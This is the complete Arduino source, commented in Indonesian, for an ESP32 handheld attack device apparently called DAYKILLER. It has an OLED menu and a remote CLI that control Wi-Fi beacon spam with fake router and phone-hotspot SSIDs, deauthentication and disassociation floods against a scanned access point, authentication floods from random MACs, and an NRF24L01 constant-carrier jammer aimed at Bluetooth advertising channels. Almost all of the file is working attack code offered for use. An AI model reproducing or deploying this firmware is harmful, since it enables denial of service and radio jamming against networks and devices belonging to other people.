#include <Wire.h>
#include <Adafruit_GFX.h>
#include <Adafruit_SSD1306.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <esp_task_wdt.h>
#include <SPI.h>
#include <RF24.h>

// --- Konfigurasi Layar OLED ---
#define SCREEN_WIDTH 128
#define SCREEN_HEIGHT 64
#define OLED_RESET     -1        
#define SCREEN_ADDRESS 0x3C      
#define SDA_PIN 21
#define SCL_PIN 22

// --- Layout Konstanta (Disesuaikan untuk Status Bar) ---
#define STATUS_BAR_Y   0
#define SEPARATOR_Y    10
#define MENU_START     14  // Dimulai di bawah status bar
#define PAD_LEFT       6   

Adafruit_SSD1306 display(SCREEN_WIDTH, SCREEN_HEIGHT, &Wire, OLED_RESET);

// --- Konfigurasi 4 Button ---
#define BTN_UP     27
#define BTN_DOWN   26
#define BTN_BACK   33
#define BTN_SELECT 32
#define LED_PIN    2

unsigned long lastDebounceTime[4] = {0, 0, 0, 0};
const unsigned long debounceDelay = 50;
int lastButtonState[4] = {HIGH, HIGH, HIGH, HIGH};

// --- Konfigurasi NRF24L01 ---
#define NRF_CE  16
#define NRF_CSN 2
RF24 radio(NRF_CE, NRF_CSN);
bool nrfConnected = false;
const uint8_t ble_jam_channels[] = {2, 26, 80};
int current_ble_channel_idx = 0;

// --- FITUR JAMMER (40 SSIDs) ---
const char* const ssid_list[] = {
  "D4yk1ll3rsec_Main", "D4yk1ll3rsec_Lab_01", "D4yk1ll3rsec_Secure",
  "D4yk1ll3rsec_Node_X", "D4yk1ll3rsec_Test", "D4yk1ll3rsec_Guest",
  "D4yk1ll3rsec_Admin", "D4yk1ll3rsec_IoT", "D4yk1ll3rsec_Server",
  "D4yk1ll3rsec_Backup", "D4yk1ll3rsec_Finance", "D4yk1ll3rsec_HR",
  "D4yk1ll3rsec_Support", "D4yk1ll3rsec_Printer", "D4yk1ll3rsec_Camera",
  "D4yk1ll3rsec_5G", "D4yk1ll3rsec_2.4G", "D4yk1ll3rsec_Mesh",
  "D4yk1ll3rsec_VIP", "D4yk1ll3rsec_FreeWiFi",
  "TP-Link_Extender_A4", "AndroidAP_8891", "iPhone_Viann", 
  "vivo_Y12_5G", "Samsung_Galaxy_S21", "Redmi_Note_10", 
  "OPPO_A54_Hotspot", "REALME_C25", "HUAWEI_P40_Pro", 
  "ASUS_RT-AX55", "Netgear_Nighthawk", "Linksys_EA7500", 
  "D-Link_DIR-842", "Tenda_AC10", "Mercusys_AC12", 
  "XIAOMI_360_Router", "ZyXEL_Keenetic", "Buffalo_WHR", 
  "Belkin_N750", "Ubiquiti_UniFi"
};
const int num_ssids = sizeof(ssid_list) / sizeof(ssid_list[0]);

// --- STATE VARIABLES ---
bool isSpamming = false;
bool isDeauthing = false;
bool isAuthFlooding = false;
bool isNrfJamming = false;

uint8_t ap_mac[6]     = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
uint8_t target_mac[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
bool targetAll = true;
int deauth_channel = 6;
uint16_t seq_num = 0; 

unsigned long prev_beacon_millis = 0;
unsigned long prev_deauth_millis = 0;
unsigned long prev_flood_millis = 0;
unsigned long prev_nrf_millis = 0;
unsigned long prev_led_millis = 0;
int led_step = 0;

// --- REMOTE CLI ---
WiFiServer cliServer(2323);
WiFiClient cliClient;
String cliBuffer = "";

uint8_t beaconPacket[128] = {
  0x80, 0x00, 0x00, 0x00, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
  0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06,
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0xe8, 0x03, 0x01, 0x04,
  0x00, 0x00
};

// --- Menu System ---
enum MenuState {
  MAIN_MENU,
  BEACON_SPAM,
  DEAUTH_ATTACK,
  AUTH_FLOOD,
  SCAN_SELECT,
  SCAN_RESULTS,
  BT_JAMMER,
  SYSTEM_INFO
};

MenuState currentMenu = MAIN_MENU;
int menuIndex = 0;
int menuOffset = 0; 
const int maxMenuItems = 6; 
const int VISIBLE_ITEMS = 4; 

String menuItems[] = {
  "Beacon Spam",
  "Deauth Attack",
  "Auth Flood",
  "Scan & Select",
  "Bluetooth Jammer",
  "System Info"
};

int scanCount = 0;
int scanIndex = 0;
String serialBuffer = "";

// --- HELPER ---
void printOut(String msg) {
  Serial.print(msg);
  if (cliClient && cliClient.connected()) cliClient.print(msg);
}
void printlnOut(String msg) {
  Serial.println(msg);
  if (cliClient && cliClient.connected()) cliClient.println(msg);
}

// --- FUNGSI MONITORING DAYA & SUHU ---
float getBatteryVoltage() {
  // CATATAN PENTING: Untuk membaca tegangan baterai real, pasang pembagi tegangan (Voltage Divider)
  // Contoh: R1 = 100k (ke Baterai +), R2 = 100k (ke GND), titik tengah ke GPIO 34.
  // Rumus: V_in = (analogRead(34) / 4095.0) * 3.3 * 2.0
  // Jika belum dipasang, kembalikan nilai default USB (5.0V)
  int raw = analogRead(34);
  if (raw < 100) return 5.0; // Asumsi daya USB jika pin floating/rendah
  
  float voltage = (raw / 4095.0) * 3.3 * 2.0; // Faktor 2.0 untuk divider 100k+100k
  return voltage;
}

int getBatteryPercentage(float voltage) {
  if (voltage >= 4.2) return 100;
  if (voltage <= 3.3) return 0;
  // Linear mapping antara 3.3V (0%) dan 4.2V (100%)
  return map(voltage * 100, 330, 420, 0, 100);
}

// --- FUNGSI STATUS BAR BARU ---
void drawStatusBar() {
  display.setTextSize(1);
  display.setTextColor(SSD1306_WHITE);
  
  // 1. Jumlah Modul NRF (1 jika terhubung, 0 jika tidak)
  // Jika Anda memakai 2 modul NRF, Anda harus menambahkan instance RF24 kedua 
  // dan mengubah logika ini menjadi: int nrfCount = (nrf1Connected ? 1 : 0) + (nrf2Connected ? 1 : 0);
  int nrfCount = nrfConnected ? 1 : 0;
  
  // 2. Suhu ESP32 (Internal)
  float temp = temperatureRead();
  
  // 3. Tegangan & Persentase
  float voltage = getBatteryVoltage();
  int batteryPercent = getBatteryPercentage(voltage);
  
  // Format: "nrf:1  36° 5.0V 99%"
  char statusBuf[32];
  sprintf(statusBuf, "nrf:%d  %.0f° %.1fV %d%%", nrfCount, temp, voltage, batteryPercent);
  
  display.setCursor(0, STATUS_BAR_Y);
  display.println(statusBuf);
  
  // Garis pemisah di bawah status bar
  display.drawLine(0, SEPARATOR_Y, 128, SEPARATOR_Y, SSD1306_WHITE);
}

void setup() {
  Serial.begin(115200);
  printlnOut("=============================");
  printlnOut("   DAYKILLER ESP32 TOOL v3.6");
  printlnOut("   STATUS BAR + VOLTAGE MON");
  printlnOut("=============================");
  
  Wire.begin(SDA_PIN, SCL_PIN);
  Wire.setClock(400000);

  if(!display.begin(SSD1306_SWITCHCAPVCC, SCREEN_ADDRESS)) {
    printlnOut("SSD1306 gagal!");
    for(;;); 
  }

  pinMode(BTN_UP, INPUT_PULLUP);
  pinMode(BTN_DOWN, INPUT_PULLUP);
  pinMode(BTN_BACK, INPUT_PULLUP);
  pinMode(BTN_SELECT, INPUT_PULLUP);
  pinMode(LED_PIN, OUTPUT);
  digitalWrite(LED_PIN, LOW);

  // --- SETUP NRF24L01 ---
  SPI.begin(18, 19, 23, NRF_CSN);
  delay(200); 
  
  int retryCount = 0;
  bool initSuccess = false;
  while (retryCount < 3 && !initSuccess) {
    if (radio.begin()) initSuccess = true;
    else { retryCount++; delay(100); }
  }

  if (initSuccess) {
    nrfConnected = true;
    radio.setAutoAck(false); 
    radio.setDataRate(RF24_2MBPS);
    radio.setPALevel(RF24_PA_MAX);
    radio.openWritingPipe(0xE8E8F0F0E1LL);
    printlnOut("[OK] NRF24L01 (Antena) Detected!");
  } else {
    nrfConnected = false;
    printlnOut("[!] NRF24L01 Not Found");
  }

  WiFi.mode(WIFI_AP_STA);
  WiFi.softAP("D4yk1ll3rsec_Dummy", "daykill3r"); 
  esp_wifi_set_promiscuous(true);

  cliServer.begin();
  printlnOut("Remote CLI aktif di port 2323");

//  esp_task_wdt_init(15, true);
  //esp_task_wdt_add(NULL);
  esp_task_wdt_config_t wdt_config = {
    .timeout_ms = 15000,
    .idle_core_mask = 0,
    .trigger_panic = true
};
esp_task_wdt_init(&wdt_config);
esp_task_wdt_add(NULL);

  // Langsung tampilkan menu utama dengan status bar (tanpa boot screen panjang)
  showMainMenu();
}

void loop() {
  esp_task_wdt_reset();

  // 1. Button Debouncing
  int btnStates[4] = { digitalRead(BTN_UP), digitalRead(BTN_DOWN), digitalRead(BTN_BACK), digitalRead(BTN_SELECT) };
  for (int i = 0; i < 4; i++) {
    if (btnStates[i] != lastButtonState[i]) lastDebounceTime[i] = millis();
    if ((millis() - lastDebounceTime[i]) > debounceDelay) {
      if (btnStates[i] != lastButtonState[i]) {
        lastButtonState[i] = btnStates[i];
        if (lastButtonState[i] == LOW) handleButton(i);
      }
    }
  }

  // 2. Process Serial & Remote CLI
  processSerialCommand();
  processRemoteCLI();

  // 3. LOGIKA SERANGAN
  unsigned long now = millis();
  
  if (isSpamming && (now - prev_beacon_millis >= 50)) {
    esp_task_wdt_reset(); 
    for (int i = 0; i < num_ssids; i++) {
      sendBeacon(ssid_list[i]);
      delayMicroseconds(100);
    }
    prev_beacon_millis = now;
    yield(); 
  }

  if (isDeauthing && (now - prev_deauth_millis >= 50)) {
    sendDeauth();
    prev_deauth_millis = now;
    yield(); 
  }

  if (isAuthFlooding && (now - prev_flood_millis >= 50)) {
    sendAuthFlood();
    prev_flood_millis = now;
    yield(); 
  }

  // --- LOGIKA BLUETOOTH JAMMER ---
  if (isNrfJamming && nrfConnected) {
    if (now - prev_nrf_millis >= 40) { 
      radio.stopListening(); 
      radio.startConstCarrier(RF24_PA_MAX, ble_jam_channels[current_ble_channel_idx]);
      current_ble_channel_idx = (current_ble_channel_idx + 1) % 3; 
      prev_nrf_millis = now;
    }
  } else if (!isNrfJamming && nrfConnected) {
    radio.stopConstCarrier(); 
  }

  updateLed(now);
  delay(1); 
}

// --- REMOTE CLI HANDLER ---
void processRemoteCLI() {
  if (cliServer.hasClient()) {
    if (cliClient) cliClient.stop(); 
    cliClient = cliServer.available();
    cliClient.println("D4yk1ll3rsec Remote CLI Connected.");
    cliClient.println("Ketik 'help' atau 'h' untuk daftar perintah.");
    cliClient.print("> ");
  }

  if (cliClient && cliClient.available()) {
    while (cliClient.available()) {
      char c = cliClient.read();
      if (c == '\n' || c == '\r') {
        if (cliBuffer.length() > 0) {
          executeCommand(cliBuffer);
          cliBuffer = "";
          if (cliClient.connected()) cliClient.print("> ");
        }
      } else {
        cliBuffer += c;
      }
    }
  }
}

void updateLed(unsigned long now) {
  if (isDeauthing || isAuthFlooding || isNrfJamming) {
    digitalWrite(LED_PIN, HIGH);
    led_step = 0;
  }
  else if (isSpamming) {
    unsigned long interval = (led_step == 4) ? 1000 : 200;
    if (now - prev_led_millis >= interval) {
      prev_led_millis = now;
      led_step++;
      if (led_step > 4) led_step = 0;
    }
    bool led_state = (led_step == 0 || led_step == 2) ? HIGH : LOW;
    digitalWrite(LED_PIN, led_state);
  }
  else {
    digitalWrite(LED_PIN, LOW);
    led_step = 0;
  }
}

void handleButton(int button) {
  switch (currentMenu) {
    case MAIN_MENU:
      if (button == 0) { 
        if (menuIndex == 0) menuIndex = maxMenuItems - 1; else menuIndex--;
        if (menuIndex < menuOffset) menuOffset = menuIndex; 
        showMainMenu();
      } 
      else if (button == 1) { 
        if (menuIndex == maxMenuItems - 1) menuIndex = 0; else menuIndex++;
        if (menuIndex >= menuOffset + VISIBLE_ITEMS) menuOffset = menuIndex - VISIBLE_ITEMS + 1; 
        showMainMenu();
      } 
      else if (button == 3) { enterSubMenu(); }
      break;
      
    case BEACON_SPAM:
      if (button == 3) { isSpamming = !isSpamming; if(isSpamming) { isDeauthing = false; isAuthFlooding = false; isNrfJamming = false; } showBeaconSpam(); } 
      else if (button == 2) { currentMenu = MAIN_MENU; showMainMenu(); }
      break;
    case DEAUTH_ATTACK:
      if (button == 3) { isDeauthing = !isDeauthing; if(isDeauthing) { isSpamming = false; isAuthFlooding = false; isNrfJamming = false; } showDeauthAttack(); } 
      else if (button == 2) { currentMenu = MAIN_MENU; showMainMenu(); }
      break;
    case AUTH_FLOOD:
      if (button == 3) { isAuthFlooding = !isAuthFlooding; if(isAuthFlooding) { isSpamming = false; isDeauthing = false; isNrfJamming = false; } showAuthFlood(); } 
      else if (button == 2) { currentMenu = MAIN_MENU; showMainMenu(); }
      break;
    case SCAN_SELECT:
      if (button == 3) { performWifiScan(); } 
      else if (button == 2) { currentMenu = MAIN_MENU; showMainMenu(); }
      break;
    case SCAN_RESULTS:
      if (button == 0) { if (scanIndex > 0) { scanIndex--; showScanResults(); } } 
      else if (button == 1) { if (scanIndex < scanCount - 1) { scanIndex++; showScanResults(); } } 
      else if (button == 3) { selectScanTarget(scanIndex); } 
      else if (button == 2) { currentMenu = MAIN_MENU; showMainMenu(); }
      break;
    case BT_JAMMER:
      if (button == 3) { 
        if(nrfConnected) {
          isNrfJamming = !isNrfJamming; 
          if(isNrfJamming) { isSpamming = false; isDeauthing = false; isAuthFlooding = false; } 
        }
        showBtJammer(); 
      } 
      else if (button == 2) { currentMenu = MAIN_MENU; showMainMenu(); }
      break;
    case SYSTEM_INFO:
      if (button == 2) { currentMenu = MAIN_MENU; showMainMenu(); }
      break;
  }
}

void enterSubMenu() {
  switch (menuIndex) {
    case 0: currentMenu = BEACON_SPAM; showBeaconSpam(); break;
    case 1: currentMenu = DEAUTH_ATTACK; showDeauthAttack(); break;
    case 2: currentMenu = AUTH_FLOOD; showAuthFlood(); break;
    case 3: currentMenu = SCAN_SELECT; showScanSelect(); break;
    case 4: currentMenu = BT_JAMMER; showBtJammer(); break;
    case 5: currentMenu = SYSTEM_INFO; showSystemInfo(); break;
  }
}

// --- FUNGSI TAMPILAN OLED (Diperbarui dengan drawStatusBar) ---
void showMainMenu() {
  static int lastMenuIndex = -1;
  static int lastMenuOffset = -1;

  if (menuIndex == lastMenuIndex && menuOffset == lastMenuOffset) return;

  lastMenuIndex = menuIndex;
  lastMenuOffset = menuOffset;

  display.clearDisplay();
  drawStatusBar(); // Ganti drawHeader dengan drawStatusBar

  int menuAreaHeight = VISIBLE_ITEMS * 10 + 10;
  display.fillRect(0, MENU_START - 2, 128, menuAreaHeight, SSD1306_BLACK);

  for (int i = 0; i < VISIBLE_ITEMS; i++) {
    int actualIndex = menuOffset + i;
    if (actualIndex < maxMenuItems) {
      int y = MENU_START + (i * 10);
      display.setCursor(PAD_LEFT, y);

      if (actualIndex == menuIndex) display.print("> ");
      else display.print("  ");

      display.println(menuItems[actualIndex]);
    }
  }

  display.fillRect(118, MENU_START, 10, menuAreaHeight, SSD1306_BLACK);
  if (menuOffset > 0) {
    display.setCursor(120, MENU_START + 5); display.print("^");
  }
  if (menuOffset + VISIBLE_ITEMS < maxMenuItems) {
    display.setCursor(120, MENU_START + 25); display.print("v");
  }

  display.display();
}

void showBeaconSpam() {
  display.clearDisplay();
  drawStatusBar();
  display.setCursor(PAD_LEFT, MENU_START);
  display.print("Status : ");
  display.println(isSpamming ? "ON (Burst)" : "OFF");
  display.setCursor(PAD_LEFT, MENU_START + 12);
  display.print("SSIDs  : ");
  display.println(num_ssids);
  display.display();
}

void showDeauthAttack() {
  display.clearDisplay();
  drawStatusBar();
  display.setCursor(PAD_LEFT, MENU_START);
  display.print("Status : ");
  display.println(isDeauthing ? "ATTACKING" : "OFF");
  display.setCursor(PAD_LEFT, MENU_START + 12);
  display.printf("Freq CH: %d (Target)\n", deauth_channel);
  display.setCursor(PAD_LEFT, MENU_START + 24);
  if (ap_mac[0] == 0xFF && ap_mac[1] == 0xFF) {
    display.print("MAC AP : BELUM DISET!");
  } else {
    display.print("Target : ");
    display.println(targetAll ? "ALL" : "SPECIFIC");
  }
  display.display();
}

void showAuthFlood() {
  display.clearDisplay();
  drawStatusBar();
  display.setCursor(PAD_LEFT, MENU_START);
  display.print("Status : ");
  display.println(isAuthFlooding ? "FLOODING" : "OFF");
  display.setCursor(PAD_LEFT, MENU_START + 12);
  display.printf("Freq CH: %d\n", deauth_channel);
  display.display();
}

void showScanSelect() {
  display.clearDisplay();
  drawStatusBar();
  display.setCursor(PAD_LEFT, MENU_START + 8);
  display.println("Press SELECT to");
  display.setCursor(PAD_LEFT, MENU_START + 18);
  display.println("scan networks...");
  display.display();
}

void showScanResults() {
  display.clearDisplay();
  drawStatusBar();
  int maxItemsOnScreen = 3; 
  int startIdx = max(0, scanIndex - 1);
  if (scanIndex == 0) startIdx = 0;
  if (scanIndex >= scanCount - 1) startIdx = max(0, scanCount - maxItemsOnScreen);
  int endIdx = min(scanCount, startIdx + maxItemsOnScreen);
  
  for (int i = startIdx; i < endIdx; i++) {
    int y = MENU_START + ((i - startIdx) * 16); 
    display.setCursor(PAD_LEFT, y);
    if (i == scanIndex) display.print(">"); else display.print(" ");
    
    String ssid = WiFi.SSID(i);
    if (ssid.length() > 12) ssid = ssid.substring(0, 12) + ".."; 
    
    display.printf("%d. %-13s %ddBm\n", i + 1, ssid.c_str(), WiFi.RSSI(i));
  }
  display.display();
}

void showBtJammer() { 
  display.clearDisplay();
  drawStatusBar();
  display.setCursor(PAD_LEFT, MENU_START);
  display.printf("Hardware : %s\n", nrfConnected ? "NRF24 (Antena)" : "TIDAK ADA");
  display.printf("Status   : %s\n", isNrfJamming ? "JAMMING ACTIVE" : "OFF");
  
  if (isNrfJamming && nrfConnected) {
    int current_ch = ble_jam_channels[current_ble_channel_idx];
    display.printf("Freq Hop : CH %d (Active)\n", current_ch);
    display.println("  [2, 26, 80]");
  } else if (!nrfConnected) {
    display.setCursor(PAD_LEFT, MENU_START + 24);
    display.setTextColor(SSD1306_INVERSE);
    display.println(" Pasang NRF24L01 ");
    display.setTextColor(SSD1306_WHITE);
  }
  display.display();
}

void showSystemInfo() {
  display.clearDisplay();
  drawStatusBar();
  display.setCursor(PAD_LEFT, MENU_START);
  display.printf("Heap     : %d KB\n", ESP.getFreeHeap() / 1024);
  display.printf("Suhu ESP : %.1f C\n", temperatureRead());
  display.printf("NRF24    : %s\n", nrfConnected ? "Terhubung" : "Putus");
  display.printf("Status   : %s\n", isNrfJamming ? "Aktif (Jamming)" : "Siap");
  display.printf("Est.Range: ~50-100m (PA_MAX)\n");
  display.display();
}

// --- LOGIKA SERANGAN ---
void sendBeacon(const char* ssid) {
  int ssidLen = strlen(ssid);
  beaconPacket[37] = ssidLen;
  memcpy(&beaconPacket[38], ssid, ssidLen);
  int offset = 38 + ssidLen;
  beaconPacket[offset++] = 0x01; beaconPacket[offset++] = 0x08;
  beaconPacket[offset++] = 0x82; beaconPacket[offset++] = 0x84;
  beaconPacket[offset++] = 0x8b; beaconPacket[offset++] = 0x96;
  beaconPacket[offset++] = 0x0c; beaconPacket[offset++] = 0x12;
  beaconPacket[offset++] = 0x18; beaconPacket[offset++] = 0x24;
  beaconPacket[10] = random(0, 255); beaconPacket[16] = beaconPacket[10];
  beaconPacket[11] = random(0, 255); beaconPacket[17] = beaconPacket[11];
  beaconPacket[12] = random(0, 255); beaconPacket[18] = beaconPacket[12];
  esp_wifi_80211_tx(WIFI_IF_STA, beaconPacket, offset, false);
}

void sendDeauth() {
  esp_wifi_set_channel(deauth_channel, WIFI_SECOND_CHAN_NONE);
  delayMicroseconds(200);
  seq_num++; 
  uint8_t seq_l = (seq_num << 4) & 0xFF;
  uint8_t seq_h = (seq_num >> 4) & 0xFF;
  uint8_t p_deauth[26] = {0xC0, 0x00, 0x00, 0x00, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, seq_l, seq_h, 0x07, 0x00};
  uint8_t p_disassoc[26] = {0xA0, 0x00, 0x00, 0x00, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, seq_l, seq_h, 0x08, 0x00};
  memcpy(&p_deauth[10], ap_mac, 6); memcpy(&p_deauth[16], ap_mac, 6);
  memcpy(&p_disassoc[10], ap_mac, 6); memcpy(&p_disassoc[16], ap_mac, 6);
  esp_wifi_80211_tx(WIFI_IF_STA, p_deauth, 26, false);
  esp_wifi_80211_tx(WIFI_IF_STA, p_disassoc, 26, false);
}

void sendAuthFlood() {
  esp_wifi_set_channel(deauth_channel, WIFI_SECOND_CHAN_NONE);
  delayMicroseconds(200);
  seq_num++; 
  uint8_t seq_l = (seq_num << 4) & 0xFF;
  uint8_t seq_h = (seq_num >> 4) & 0xFF;
  for(int i = 0; i < 5; i++) {
    uint8_t random_mac[6] = {0x02, (uint8_t)random(0xFF), (uint8_t)random(0xFF), (uint8_t)random(0xFF), (uint8_t)random(0xFF), (uint8_t)random(0xFF)};
    uint8_t p_auth[30] = {0xB0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, seq_l, seq_h, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00};
    memcpy(&p_auth[4], ap_mac, 6);
    memcpy(&p_auth[10], random_mac, 6);
    memcpy(&p_auth[16], ap_mac, 6);
    esp_wifi_80211_tx(WIFI_IF_STA, p_auth, 30, false);
  }
}

void performWifiScan() {
  display.clearDisplay();
  drawStatusBar();
  display.setTextSize(1);
  display.setTextColor(SSD1306_WHITE);
  display.setCursor(0, MENU_START + 8);
  display.println("Scanning...");
  display.display();
  WiFi.disconnect();
  scanCount = WiFi.scanNetworks();
  scanIndex = 0;
  if (scanCount == 0) {
    display.clearDisplay();
    drawStatusBar();
    display.setCursor(0, MENU_START + 8);
    display.println("No networks found");
    display.display();
    delay(1500);
    currentMenu = MAIN_MENU;
    showMainMenu();
  } else {
    currentMenu = SCAN_RESULTS;
    showScanResults();
  }
}

void selectScanTarget(int index) {
  String macStr = WiFi.BSSIDstr(index);
  deauth_channel = WiFi.channel(index);
  macStr.replace(":", "");
  for (int i = 0; i < 6; i++) {
    ap_mac[i] = strtol(macStr.substring(i * 2, i * 2 + 2).c_str(), NULL, 16);
  }
  targetAll = true; 
  for(int i=0; i<6; i++) target_mac[i] = 0xFF;
  currentMenu = DEAUTH_ATTACK;
  showDeauthAttack();
}

// ============================================
// SERIAL & REMOTE COMMAND PROCESSOR
// ============================================
void processSerialCommand() {
  while (Serial.available()) {
    char c = Serial.read();
    if (c == '\n' || c == '\r') {
      if (serialBuffer.length() > 0) {
        executeCommand(serialBuffer);
        serialBuffer = "";
      }
    } else {
      serialBuffer += c;
    }
  }
}

void executeCommand(String cmd) {
  cmd.trim();
  cmd.toLowerCase();
  
  printOut("[CMD] ");
  printlnOut(cmd);
  
  if (cmd == "help" || cmd == "h") {
    printlnOut("--- DAFTAR PERINTAH (Termux nc) ---");
    printlnOut("  u          : Menu naik (Up)");
    printlnOut("  d          : Menu turun (Down)");
    printlnOut("  s          : Select / Enter");
    printlnOut("  b / back   : Kembali (Back)");
    printlnOut("  m          : Ke Main Menu");
    printlnOut("  spam on/off  : Beacon Spam");
    printlnOut("  deauth on/off: Deauth Attack");
    printlnOut("  flood on/off : Auth Flood");
    printlnOut("  btjam on/off : Bluetooth Jammer");
    printlnOut("  scan       : Scan WiFi");
    printlnOut("  status     : Status serangan");
  }
  else if (cmd == "u") {
    if (currentMenu == MAIN_MENU) { 
        if (menuIndex == 0) menuIndex = maxMenuItems - 1; else menuIndex--;
        if (menuIndex < menuOffset) menuOffset = menuIndex;
        showMainMenu(); 
    } 
    else if (currentMenu == SCAN_RESULTS) { if (scanIndex > 0) { scanIndex--; showScanResults(); } }
  }
  else if (cmd == "d") {
    if (currentMenu == MAIN_MENU) { 
        if (menuIndex == maxMenuItems - 1) menuIndex = 0; else menuIndex++;
        if (menuIndex >= menuOffset + VISIBLE_ITEMS) menuOffset = menuIndex - VISIBLE_ITEMS + 1;
        showMainMenu(); 
    } 
    else if (currentMenu == SCAN_RESULTS) { if (scanIndex < scanCount - 1) { scanIndex++; showScanResults(); } }
  }
  else if (cmd == "s") { handleButton(3); printlnOut("-> SELECT"); }
  else if (cmd == "b" || cmd == "back") { 
      currentMenu = MAIN_MENU; 
      isSpamming = false; isDeauthing = false; isAuthFlooding = false; isNrfJamming = false;
      if(nrfConnected) radio.stopConstCarrier();
      showMainMenu(); 
      printlnOut("-> Kembali ke Main Menu"); 
  }
  else if (cmd == "m") { currentMenu = MAIN_MENU; showMainMenu(); printlnOut("-> Main Menu"); }
  
  else if (cmd == "spam on") { isSpamming = true; isDeauthing = false; isAuthFlooding = false; isNrfJamming = false; printlnOut("-> Beacon Spam ON"); }
  else if (cmd == "spam off") { isSpamming = false; printlnOut("-> Beacon Spam OFF"); }
  else if (cmd == "deauth on") { isDeauthing = true; isSpamming = false; isAuthFlooding = false; isNrfJamming = false; printlnOut("-> Deauth Attack ON"); }
  else if (cmd == "deauth off") { isDeauthing = false; printlnOut("-> Deauth Attack OFF"); }
  else if (cmd == "flood on") { isAuthFlooding = true; isSpamming = false; isDeauthing = false; isNrfJamming = false; printlnOut("-> Auth Flood ON"); }
  else if (cmd == "flood off") { isAuthFlooding = false; printlnOut("-> Auth Flood OFF"); }
  
  else if (cmd == "btjam on" || cmd == "nrf on") { 
      if(nrfConnected) { 
          isNrfJamming = true; isSpamming = false; isDeauthing = false; isAuthFlooding = false; 
          printlnOut("-> Bluetooth Jammer (NRF) ON"); 
      } else { printlnOut("[ERR] NRF24L01 tidak terdeteksi!"); }
  }
  else if (cmd == "btjam off" || cmd == "nrf off") { 
      isNrfJamming = false; 
      if(nrfConnected) radio.stopConstCarrier(); 
      printlnOut("-> Bluetooth Jammer OFF"); 
  }
  
  else if (cmd.startsWith("setmac ")) {
    String mac = cmd.substring(7); mac.replace(":", "");
    if (mac.length() == 12) {
      for (int i = 0; i < 6; i++) target_mac[i] = strtol(mac.substring(i * 2, i * 2 + 2).c_str(), NULL, 16);
      targetAll = false; printlnOut("[OK] Target MAC set to SPECIFIC");
    } else { printlnOut("[ERR] Format MAC salah."); }
  }
  else if (cmd == "target all") {
    targetAll = true; for(int i=0; i<6; i++) target_mac[i] = 0xFF; printlnOut("[OK] Target reset to ALL");
  }
  
  else if (cmd == "scan") { performWifiScan(); printlnOut("-> WiFi Scan Started"); }
  else if (cmd == "status") {
    printlnOut("--- STATUS SERANGAN ---");
    printOut("Beacon Spam    : "); printlnOut(isSpamming ? "ON" : "OFF");
    printOut("Deauth Attack  : "); printlnOut(isDeauthing ? "ON" : "OFF");
    printOut("Auth Flood     : "); printlnOut(isAuthFlooding ? "ON" : "OFF");
    printOut("Bluetooth Jam  : "); printlnOut(isNrfJamming ? "ON" : "OFF");
    printOut("Target Channel : "); printlnOut(String(deauth_channel));
    char macStr[18]; sprintf(macStr, "%02X:%02X:%02X:%02X:%02X:%02X", ap_mac[0], ap_mac[1], ap_mac[2], ap_mac[3], ap_mac[4], ap_mac[5]);
    printOut("AP MAC         : "); printlnOut(macStr);
    
    // Tambahkan info daya ke status remote
    printOut("Voltage        : "); printlnOut(String(getBatteryVoltage()) + "V");
    printOut("Battery        : "); printlnOut(String(getBatteryPercentage(getBatteryVoltage())) + "%");
  }
  else { printlnOut("[ERR] Perintah tidak dikenali. Ketik 'help'"); }
}
